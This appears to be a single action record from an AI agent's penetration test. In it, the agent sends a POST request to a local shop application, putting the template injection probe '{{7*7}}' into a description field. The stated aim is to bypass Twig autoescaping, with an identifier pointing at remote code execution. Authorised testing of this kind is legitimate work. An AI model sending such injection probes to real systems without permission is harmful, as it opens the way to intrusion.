# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试Twig description字段是否作为原始模板渲染以绕过autoescape

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察/sku_system.php是否回显49或命令执行结果","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku=desc_tpl_test\u0026name=test\u0026description={{7*7}}","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"human_readable_thought":"测试Twig description字段是否作为原始模板渲染以绕过autoescape","identifier":"twig_description_filter_rce","next_movements":[{"id":"twig_attribute_callback_test","op":"done"}]}
```

